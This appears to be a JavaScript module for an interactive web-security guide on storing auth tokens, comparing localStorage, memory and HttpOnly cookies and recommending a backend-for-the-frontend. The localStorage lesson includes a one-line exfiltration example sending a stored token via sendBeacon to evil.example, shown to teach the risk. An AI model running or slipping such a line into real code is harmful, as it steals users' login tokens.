(() => {
  // Small drawing helpers for this file's pictures. They are drawn 360 wide, so they fit on a phone.
  const T = (x, y, s, c = 'd-text d-mid') => `<text class="${c}" x="${x}" y="${y}">${s}</text>`;
  const B = (x, y, w, h, c, ...lines) => `<rect class="${c}" x="${x}" y="${y}" width="${w}" height="${h}" rx="8"/>` +
    lines.map((l, i) => T(x + w / 2, y + h / 2 + 5 + (i - (lines.length - 1) / 2) * 18, l, (i ? 'd-dim d-small' : 'd-bold') + ' d-mid')).join('');
  const A = d => `<path class="d-arrow" d="${d}"/>`;
  const L = d => `<path class="d-line" d="${d}"/>`;

  const frames = list => list.map(([caption, svg]) => `<g class="step-frame" data-caption="${caption.replace(/"/g, '&quot;')}">${svg}</g>`).join('');

  registerGuide('auth-token-storage', {
    schema: 3,
    id: 'auth-token-storage',
    track: 'security',
    order: 3,
    level: 'Medium',
    title: 'Where to store auth tokens: memory, cookies or localStorage',
    concepts: ['security', 'auth', 'cookies', 'storage'],
    verified: '2026-12-29',
    goal: 'After this guide you can say where a login should be stored in the browser, and give reasons for it.',
    ask: ['Compare `localStorage`, **memory** and an **`HttpOnly` cookie**. What can an untrusted script do in each case?', 'A cookie brings CSRF, a header does not. Why do people still **prefer the cookie**?', 'What is a **backend for the frontend**?', 'How do you **end** a login, now, on all devices?'],
    plain: 'After logging in, the browser must remember who you are. Many tutorials store a token in `localStorage`. Why do security people advise against it, and what is better?',
    start: {
      know: 'You know `localStorage` and cookies, and roughly what XSS is: untrusted code that runs in your page.',
      need: 'We compare three places, always with the same question: **what can an untrusted script do if it runs in my page?** From the answers the best solution follows almost by itself.'
    },
    words: [
      ['Token', 'A text that proves: this person is logged in. Anyone who has it may enter.'], ['Access token', 'Valid for a few minutes, goes along with each request.'], ['Refresh token', 'Valid for days, and fetches new access tokens.'], ['JWT', 'A signed token with content that everybody can read.'], ['Session id', 'A random number. What belongs to it is stored on the server.'], ['XSS', 'Untrusted code runs in your page.'], ['HttpOnly', 'JavaScript cannot read this cookie.'], ['Backend for the frontend', 'A small server of your own between browser and API.'], ['Rotation', 'Each refresh token works only once.']
    ],
    big: [
      { figure: 'places' },
      { table: { title: 'What can an untrusted script do?', head: ['Place', 'Take it away?', 'Misuse it in the open page?'], rows: [['`localStorage`', 'yes, valid for weeks', 'yes'], ['memory', 'with effort, valid for minutes', 'yes'], ['`HttpOnly` cookie', 'no', 'yes']] } }
    ],
    lesson: [
      {
        title: 'What is stored at all?',
        body: [
          { word: ['Token', 'Like a password for a limited time. The server does not ask who sends it. Having it is enough.'] },
          { word: ['Session id', 'The simplest kind: a random number. The server looks up what belongs to it.'] },
          { word: ['JWT', 'The other kind: the content is inside, and signed. The server checks the signature and needs no list.'] },
          { play: { id: 'jwt', title: 'Try it: look into a JWT', js: "// a JWT has three parts: head.content.signature\nconst content = btoa(JSON.stringify({ user: 7, name: 'Asha', ends: 1830000000 }));\nconst jwt = btoa('{\"alg\":\"HS256\"}') + '.' + content + '.a7f3signature';\n\nconst [, middle] = jwt.split('.');\nconsole.log(JSON.parse(atob(middle)));", task: 'You did not need a password for this. So what must never be in a JWT?' } },
          { think: { q: 'The JWT is signed. Does this protect against theft?', a: 'No. The signature protects against **changes**. A copy is just as valid as the original.' } }
        ]
      },
      {
        title: 'What does the signature do?',
        body: [
          'You saw that everybody can read a JWT. Then why does the server trust it? Because of the third part.',
          'The server calculates a **fingerprint** of the first two parts, together with a secret key. Only it knows the key. When the token comes back, it calculates again and compares. If someone has changed one letter, the results differ.',
          { play: { id: 'sign', title: 'Try it: change a token', task: 'Give the attacker the real key. What do you see, and what follows for the key?', js: "// a toy fingerprint. Real ones use HMAC-SHA256 or RS256\nconst print = text => { let h = 7; for (const c of text) h = (h * 31 + c.charCodeAt(0)) >>> 0; return h.toString(36); };\nconst KEY = 'only the server knows this';\n\nconst make = data => { const body = btoa(JSON.stringify(data)); return body + '.' + print(body + KEY); };\nfunction read(token) {\n  const [body, signature] = token.split('.');\n  if (print(body + KEY) !== signature) return 'refused: changed';\n  const data = JSON.parse(atob(body));\n  return data.ends < 1830000000 ? 'refused: too old' : 'welcome, ' + data.role;\n}\n\nconst token = make({ user: 7, role: 'customer', ends: 1830000900 });\nconsole.log(read(token));\n\nconst [, signature] = token.split('.');\nconst forged = btoa(JSON.stringify({ user: 7, role: 'admin', ends: 1830000900 })) + '.' + signature;\nconsole.log(read(forged));\nconsole.log(read(make({ user: 7, role: 'customer', ends: 1 })));" } },
          { table: { title: 'What must the server check?', head: ['Part', 'Question'], rows: [
            ['signature', 'has nobody changed it?'],
            ['`exp`', 'is it still valid? The time is in seconds, not milliseconds.'],
            ['`iss` (issuer)', 'does it come from the right login server?'],
            ['`aud` (audience)', 'is it meant for **my** API?'],
            ['`alg`', 'is it the method that I expect? Never take the one from the token without a check.']
          ] } },
          'The last row was a famous hole. A token could say `"alg": "none"`, which means "I am not signed", and careless servers believed it. So use a known library and fix the method in it.',
          'In the browser you check nothing of this. You may read the content, for example to show the name. But a decision about rights is made only by the server.',
          { think: { q: 'Your page shows the admin menu if `role` is `admin` in the token. Is that a hole?', a: 'No, as long as the server checks each action. A user can change the page in their own browser, but this gives them only a menu and no rights.' } }
        ]
      },
      {
        title: 'localStorage: one line is enough',
        body: [
          { word: ['XSS', 'Untrusted code can get into your page, for example by an attacked npm package or a badly inserted comment. Then it can do everything that your code can do:'] },
          { code: { label: 'an untrusted script', lang: 'js', src: "navigator.sendBeacon('https://evil.example', localStorage.getItem('token'));" } },
          'The token is gone. The attacker uses it from **their** computer, as long as it is valid. Closing the page does not help.',
          'Encrypting is no solution: your page needs the key, so the untrusted script has it too.',
          { demo: 0 },
          { think: { q: 'Is `sessionStorage` better?', a: 'Hardly. It is emptied when the tab is closed, but a script can read it just as easily.' } }
        ]
      },
      {
        title: 'In memory',
        body: [
          { word: ['Access token', 'It is valid for only 5 to 15 minutes and is kept in a variable. It is not on the disk.'] },
          { word: ['Refresh token', 'It is in an `HttpOnly` cookie. After reloading, the page uses it to fetch a new access token.'] },
          { stepper: 'refresh' },
          'That is much better. But an untrusted script can listen to requests, or ask for a new token itself. It ends when the page is closed and the few minutes are over.',
          { think: { q: 'Why not give the access token a year, then you need no refresh token?', a: 'A stolen token would be valid for a year, and you could not take it back.' } }
        ]
      },
      {
        title: 'Several tabs, one login',
        body: [
          'In memory means: in **one** tab. If the user opens a second one, it knows nothing. It gets a token of its own through the refresh cookie. So far this is fine.',
          'It becomes difficult with rotation, where each refresh token works only once. Two tabs wake up at the same moment and renew with the **same** cookie. The server sees the old token for the second time, thinks of a thief, and logs everybody out.',
          'A lock helps. The browser has one that applies to all tabs of an origin:',
          { lines: { title: 'Only one tab renews', lang: 'js', rows: [
            ["await navigator.locks.request('refresh', async () => {", 'Wait until no other tab holds the lock "refresh".'],
            ['  if (stillValid(token)) return;', 'Has someone done it in the meantime? Then there is nothing to do.'],
            ['  token = await renew();', 'Otherwise renew. All other tabs wait.'],
            ['});', 'At the end, the lock opens by itself, even after an error.']
          ] } },
          'How does the second tab learn the new token? By a `BroadcastChannel`, a common line for all tabs of the origin. The first tab writes "here is the new one". The logout goes the same way: one tab says "logged out", and all go to the login page.',
          'On the server you can add a small mercy: the old refresh token still works for some seconds after the exchange. This also covers the case that the answer was lost on the way.',
          'With the backend for the frontend you need **none** of this. All tabs share the same cookie, and only the server renews. That is one more reason for it.',
          { think: { q: 'The user logs out in tab 1. Tab 2 has been open for an hour. What does it show?', a: 'Without a message, it goes on showing the old data until the next request gets a 401. So send the logout to all tabs and empty the page there.' } }
        ]
      },
      {
        title: 'HttpOnly cookie with a small server',
        body: [
          { word: ['HttpOnly', 'JavaScript cannot see the cookie, neither yours nor untrusted code. So it cannot be taken away.'] },
          { word: ['Backend for the frontend', 'A small server of your own. It keeps the tokens. The browser only gets a cookie with a random session id.'] },
          { stepper: 'bff' },
          { list: ['The page calls `/api/orders` on your own server, without any token.', 'The server finds the session, attaches the real token, and asks the API.', 'It only passes on addresses that this page really needs.'] },
          'That is the recommendation for most applications today. With Next.js you already have such a server.',
          { think: { q: 'What about CSRF, now that a cookie is used again?', a: 'It is solvable: `SameSite=Lax` and a check of the origin on the server. A stolen token is not solvable.' } }
        ]
      },
      {
        title: 'What a cookie does not prevent',
        body: [
          'An untrusted script cannot read the cookie. But it can send requests **in the open page**, and the browser attaches the cookie. So `HttpOnly` prevents theft, not misuse.',
          'That is why you also need:',
          { ordered: ['Prevent XSS: insert text as text, and a strict Content Security Policy.', 'Ask once more before important steps: password or passkey when changing the email or paying.', 'Limits on the server: not 500 orders per minute.'] },
          { demo: 1 },
          { think: { q: 'So is the place of storage unimportant?', a: 'No. It makes a big difference whether the damage ends when the tab is closed, or goes on for weeks from anywhere.' } }
        ]
      },
      {
        title: 'Ending a login',
        body: [
          '"Log out" must end the session **on the server**. If only the browser forgets the token, a copy keeps on working.',
          { play: { id: 'sessions', title: 'Try it: sessions on the server', js: "const sessions = new Map();\nlet number = 0;\n\nconst open = (user, device) => { const id = 's' + ++number; sessions.set(id, { user, device }); return id; };\nconst find = id => sessions.get(id) ?? null;\nconst close = id => sessions.delete(id);\nconst closeAll = user => { for (const [id, s] of sessions) if (s.user === user) sessions.delete(id); };\n\nconst phone = open('asha', 'phone');\nconst laptop = open('asha', 'laptop');\nconst ravi = open('ravi', 'laptop');\n\nclose(phone);\nconsole.log('phone:', find(phone), '| laptop:', find(laptop).device);\n\ncloseAll('asha');\nconsole.log('laptop:', find(laptop), '| ravi:', find(ravi).device);", task: 'When should a program call `closeAll` by itself?' } },
          { word: ['Rotation', 'If there are refresh tokens in the browser, each works only **once** and is replaced by a new one. If an old one appears again, someone has a copy: then end the whole login.'] },
          { think: { q: 'With a JWT the server has no list. How do you end it at once?', a: 'You cannot, without a list of blocked ones. So let it live only for a few minutes.' } }
        ]
      }
    ],
    deeper: [
      { title: 'Page and API on different domains', body: [
        'A cookie of `api.other.com` is a third-party cookie on your page and often blocked. With a backend for the frontend, or with `api.example.com` under your own domain, the problem disappears.'
      ] },
      { title: 'A new id after logging in', body: [
        'Always create a **new** session id when someone logs in. Otherwise an attacker could have placed a known one beforehand.'
      ] },
      { title: 'Two deadlines', body: [
        'A session ends after 30 minutes without use, and after 12 hours at the latest. For less important pages both may be longer.'
      ] },
      { title: 'Web workers', body: [
        'A token in a worker cannot be read directly by the page. But an untrusted script can ask the worker for requests. It is an obstacle, not a wall.'
      ] }
    ],
    walk: [
      'The small server in between, reduced to the essentials:',
      { code: { label: 'bff.js', lang: 'js', src: "import { randomBytes, createHash } from 'node:crypto';\n\nconst hash = id => createHash('sha256').update(id).digest('hex');\nconst sessions = new Map();                                     // in real life: a database\nconst ALLOWED = ['/orders', '/profile'];\n\nexport function login(user, tokens) {\n  const id = randomBytes(32).toString('base64url');             // random, new for each login\n  sessions.set(hash(id), { user, tokens, opened: Date.now() });\n  return `__Host-id=${id}; Path=/; Secure; HttpOnly; SameSite=Lax`;\n}\n\nexport function find(id) {\n  const session = sessions.get(hash(id ?? ''));\n  if (!session) return null;\n  if (Date.now() - session.opened > 12 * 3600e3) { sessions.delete(hash(id)); return null; }\n  return session;\n}\n\nexport async function forward(id, path) {\n  const session = find(id);\n  if (!session) return { status: 401 };\n  if (!ALLOWED.includes(path)) return { status: 404 };\n  const answer = await fetch('https://api.example.com' + path, {\n    headers: { authorization: 'Bearer ' + session.tokens.access },   // only here, never in the browser\n  });\n  return { status: answer.status, body: await answer.text() };\n}\n\nexport function logout(id) {\n  sessions.delete(hash(id ?? ''));\n  return '__Host-id=; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=0';\n}" } },
      { lines: { title: 'Why like this?', lang: 'js', rows: [
        ['randomBytes(32)', 'Cannot be guessed. Never `Math.random()`.'],
        ['hash(id)', 'If someone steals the list, they cannot use the ids.'],
        ['ALLOWED', 'Only what this page needs. Otherwise everything would be open.'],
        ['Max-Age=0', 'Also tells the browser to forget the cookie.']
      ] } },
      'And in the page there is nothing left of it: `fetch(\'/api/orders\')`. No token, no header, no storage.'
    ],
    mistakes: [
      { wrong: 'The JWT is signed, so `localStorage` is all right.', right: 'The signature protects against changes, not against copies.' },
      { wrong: 'Encrypt the token before storing it.', right: 'The key is in the page as well.' },
      { wrong: 'Cookies are unsafe because of CSRF.', right: 'CSRF can be solved. A stolen token cannot be taken back.' },
      { wrong: 'With `HttpOnly`, XSS is no longer a danger.', right: 'The cookie cannot be stolen, but it can be used in the open page.' },
      { wrong: '"Log out" deletes the token in the browser.', right: 'End the session on the server.' },
      { wrong: 'Letting each open tab renew the refresh token by itself.', right: 'Use a lock with `navigator.locks`, or let a small server do the renewing.' },
      { wrong: 'Deciding in the browser what a user may do, because the JWT says `admin`.', right: 'Only show or hide things with it. The server checks each action.' }
    ],
    say: [
      'I compare the places by what an untrusted script can do. In localStorage it takes the token with one line and uses it for weeks from anywhere.',
      'Memory with a refresh cookie is better, but a script can still listen or renew. My first choice is a small server of our own: it keeps the tokens, and the browser only has a random session id in an HttpOnly cookie.',
      'For this I need protection against CSRF, so SameSite and a check of the origin. A script can still act in the open page. Against that there is a strict CSP and a second question before important steps. And I can end every session on the server.'
    ],
    follow: [
      ['How do people stay logged in for 30 days without a big risk?', 'Separate "we know you" from "you may do everything". For looking, the old session is enough. For money or a new password, ask again.'],
      ['How do you render a page on the server for someone who is logged in?', 'The cookie comes along with the request for the page, so the server knows who it is. With a token in memory this would not work.'],
      ['What about a phone app?', 'There the token goes into the secure store of the system (Keychain or Keystore), not into a file.'],
      ['When is `localStorage` still acceptable?', 'For things without value, such as a chosen theme. Never for something that opens an account.'],
      ['What does a server check in a JWT?', 'The signature with a fixed method, the end time, the issuer and the audience. Only then does it believe the content.'],
      ['What is difficult with several tabs?', 'They can renew at the same time with the same refresh token. With rotation this looks like a theft. A common lock or a backend for the frontend solves it.']
    ],
    quiz: [
      ['How does a script steal a token from `localStorage`?', 'With one line that reads and sends it.'],
      ['What does the signature of a JWT protect against?', 'Changes, not theft.'],
      ['What can a script not do with an `HttpOnly` cookie?', 'Read it and take it away.'],
      ['What does the browser hold with a backend for the frontend?', 'Only a random session id.'],
      ['Where must a session be ended?', 'On the server.'],
      ['Why do access tokens live only for minutes?', 'So that a stolen one soon becomes worthless.'],
      ['In which unit is `exp` in a JWT?', 'In seconds since 1970. `Date.now()` gives milliseconds, so divide by 1000.']
    ],
    takeaways: [
      'Ask: what can an untrusted script do?',
      'Nothing valuable in `localStorage`.',
      'First choice: `HttpOnly` cookie and a small server.',
      '`HttpOnly` prevents theft, not misuse.',
      'Logging out happens on the server.'
    ],
    figures: [
      {
        id: 'places', viewBox: '0 0 360 180', title: 'Three places',
        desc: 'Inside the page: localStorage and memory, reachable for scripts. Outside: the HttpOnly cookie, only reachable for the browser.',
        caption: 'A script reaches everything inside the page, but not the HttpOnly cookie.',
        svg: `${B(8, 8, 214, 162, 'f-grey', '')}${T(20, 30, 'the page', 'd-bold')}${B(20, 42, 190, 52, 'f-red', 'localStorage', 'for weeks')}${B(20, 106, 190, 52, 'f-yellow', 'memory', 'until it is closed')}${B(238, 60, 114, 66, 'f-green', 'Cookie', 'HttpOnly')}${T(295, 150, 'only the browser', 'd-dim d-small d-mid')}`
      }
    ],
    steppers: [
      {
        id: 'refresh', viewBox: '0 0 360 170', title: 'Access and refresh token',
        desc: 'The access token is in memory, the refresh token in the cookie. After reloading, memory is empty. The cookie fetches a new access token.',
        svg: frames([['token A', 'f-green', 'f-grey', 'You are logged in. Token A is in memory, the refresh token in the cookie.', ''], ['empty', 'f-red', 'f-grey', 'You reload the page. Memory is empty, but the cookie is still there.', ''], ['empty', 'f-red', 'f-yellow', 'The page asks for a new token. The browser attaches the cookie by itself.', 'sends the cookie'], ['token B', 'f-green', 'f-grey', 'The server answers with token B. It is valid for some minutes.', '']].map(([m, c, k, t, s]) => [t, `${B(16, 20, 150, 56, c, 'Memory', m)}${B(16, 100, 150, 56, k, 'Cookie', 'refresh token')}${B(240, 60, 112, 56, 'f-blue', 'Server')}${s ? A('M166 128 L236 98') + T(200, 150, s, 'd-dim d-small') : ''}${m === 'token B' ? A('M240 80 L170 52') : ''}`]))
      },
      {
        id: 'bff', viewBox: '0 0 360 150', title: 'A request through your own server',
        desc: 'The browser sends the cookie with the session id. The own server finds the token and asks the API. The answer returns without a token.',
        svg: frames([[1, 'The page asks its own server. Only the session id goes along.'], [2, 'The server looks up the session, takes the real token and asks the API.'], [3, 'The data come back. The token has never been in the browser.']].map(([k, t]) => [t, `${B(4, 30, 100, 60, k === 1 ? 'f-yellow' : 'f-grey', 'Browser', 'id 8f2a')}${B(130, 30, 100, 60, k === 2 ? 'f-yellow' : 'f-blue', 'Server', 'has the token')}${B(256, 30, 100, 60, k === 3 ? 'f-green' : 'f-grey', 'API')}${k === 1 ? A('M104 60 H127') : k === 2 ? A('M230 60 H253') : A('M256 48 H233') + A('M130 48 H107')}${T(180, 124, ['', 'cookie: id 8f2a', 'Bearer token', 'orders'][k], 'd-text d-mid')}`]))
      }
    ],
    demos: [
      {
        title: 'An untrusted script in your page',
        intro: 'Choose the place. Then the script tries to take the login.',
        markup: `<div class="demo-controls"><label>Place <select class="st-p"><option value="l">localStorage</option><option value="m">memory</option><option value="c">HttpOnly cookie</option></select></label><button type="button" class="st-b">Run the untrusted script</button></div><div class="demo-stage"><p>The attacker has: <b class="st-o"></b></p></div><p class="demo-readout st-r" aria-live="polite"></p>`,
        css: '',
        js(root, G) {
          const $ = s => root.querySelector(s); const A = { l: ['the token, for weeks', 'One line was enough. It works from any computer, also when your page is closed.'], m: ['a token, for a few minutes', 'It had to listen to a request. After some minutes it is worthless.'], c: ['nothing to take away', 'It cannot read the cookie. But as long as the page is open, it can send requests in your name.'] };
          const reset = () => { $('.st-o').textContent = 'nothing yet'; G.put($('.st-r'), 'Everything is quiet.'); };
          $('.st-b').addEventListener('click', () => { const [o, r] = A[$('.st-p').value]; $('.st-o').textContent = o; G.put($('.st-r'), r); }); $('.st-p').addEventListener('change', reset); reset();
        },
        read: 'The question is not only "can something happen", but "how long and from where".'
      },
      {
        title: 'Ask again before important steps',
        intro: 'You logged in some time ago. What may you do without being asked?',
        markup: `<div class="demo-controls"><label>Last login (minutes ago) <input type="range" min="0" max="120" step="5" value="60" class="as-m"></label></div><div class="demo-stage"><ul class="as-u"></ul></div><p class="demo-readout as-r" aria-live="polite"></p>`,
        css: '',
        js(root, G) {
          const $ = s => root.querySelector(s);
          function draw() { const m = +$('.as-m').value; const L = [['look at orders', 999], ['put something in the cart', 999], ['pay', 30], ['change the email', 10]]; $('.as-u').replaceChildren(...L.map(([n, x]) => { const e = document.createElement('li'); e.textContent = n + ': ' + (m <= x ? 'yes' : 'please confirm first'); return e; })); G.put($('.as-r'), m + ' minutes since the last login.'); }
          $('.as-m').addEventListener('input', draw); draw();
        },
        read: 'The server remembers when someone last proved who they are.'
      }
    ],
    prereqs: [['cookies-samesite-csrf', 'what a cookie line means'], ['xss', 'how untrusted code gets into a page'], ['frontend-api-client', 'one place for all requests']],
    related: ['cookies-samesite-csrf', 'oauth-pkce-sso-logout', 'security-headers-csp', 'xss', 'frontend-api-client'],
    staff: [
      'Exchange old tokens for sessions quietly, and set a last day.',
      'Keep the extra server thin, and its store as safe as the database.',
      'Show people their devices, with a button behind each one.',
      'Ask once more before steps that cost something.'
    ],
    sources: [
      ['RFC 10017: OAuth 2.0 for Browser-Based Applications', 'https://www.rfc-editor.org/rfc/rfc10017.html'],
      ['OWASP: Session Management Cheat Sheet', 'https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html'],
      ['OWASP: HTML5 Security Cheat Sheet, local storage', 'https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html'],
      ['MDN: Secure cookie configuration', 'https://developer.mozilla.org/en-US/docs/Web/Security/Practical_implementation_guides/Cookies'],
      ['RFC 9700: Best Current Practice for OAuth 2.0 Security', 'https://www.rfc-editor.org/rfc/rfc9700.html'],
      ['MDN: Clear-Site-Data', 'https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Clear-Site-Data'],
      ['Google: Protecting cookies with Device Bound Session Credentials', 'https://blog.google/security/protecting-cookies-with-device-bound-session-credentials/?hl=en'],
      ['MDN: Web Locks API', 'https://developer.mozilla.org/en-US/docs/Web/API/Web_Locks_API']
    ],
    portal: {
      good: ['Compare the places by what XSS gets. `localStorage`: the token, usable for weeks from anywhere. Memory + `HttpOnly` refresh cookie: a script can listen or renew, but only while the page is open. `HttpOnly` prevents theft, not misuse.', 'First choice: backend for the frontend. The browser holds a random id in a `__Host-` `HttpOnly; Secure; SameSite=Lax` cookie; the server holds the tokens, forwards only allowed paths and ends sessions at once. Needs a CSRF check.'],
      code: { lang: 'js', tags: ['security', 'auth'], src: "// the tokens stay on the server, the browser gets a number that says nothing\nimport { randomBytes, createHash } from 'node:crypto';\nconst hash = id => createHash('sha256').update(id).digest('hex');\nconst sessions = new Map();\n\nfunction login(user, tokens) {\n  const id = randomBytes(32).toString('base64url');            // new for each login\n  sessions.set(hash(id), { user, tokens, opened: Date.now() });\n  return `__Host-id=${id}; Path=/; Secure; HttpOnly; SameSite=Lax`;\n}\nfunction logout(id) {\n  sessions.delete(hash(id ?? ''));                              // on the server, not only in the browser\n  return '__Host-id=; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=0';\n}" }
    }
  });
})();
